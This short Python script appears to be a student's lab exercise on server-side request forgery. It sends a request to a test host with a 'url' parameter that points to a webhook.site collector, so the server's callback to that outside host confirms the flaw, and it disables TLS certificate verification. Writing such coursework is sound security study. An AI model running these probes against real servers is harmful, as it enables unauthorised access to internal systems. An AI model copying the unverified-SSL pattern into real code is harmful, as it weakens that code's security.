# Daniel Alvarez
# 101589165

# server side request forgery 
# requests without the necessary validation, which would allow an attacker to make the server access internal systems,
# services, or sensitive cloud that are normally not reachable. It is a security risk because it can lead to data leaks,
# or credential theft.

import urllib.parse
import urllib.request
import ssl

ssl_context = ssl._create_unverified_context()

BASE_URL = "https://webhook.0x10.cloud"

WEBHOOK_URL = "https://webhook.site/de653099-bbbc-4515-810a-f31b87f4b295"

try:
    query = urllib.parse.urlencode({"url": WEBHOOK_URL})
    full_url = f"{BASE_URL}?{query}"

    print(f"[+] Sending request to: {full_url}")

    with urllib.request.urlopen(full_url, context=ssl_context, timeout=10) as response:
        data = response.read().decode("utf-8", errors="ignore")
        print(f"[+] Response:\n{data[:200]}")

except Exception as e:
    print(f"[-] Error: {e}")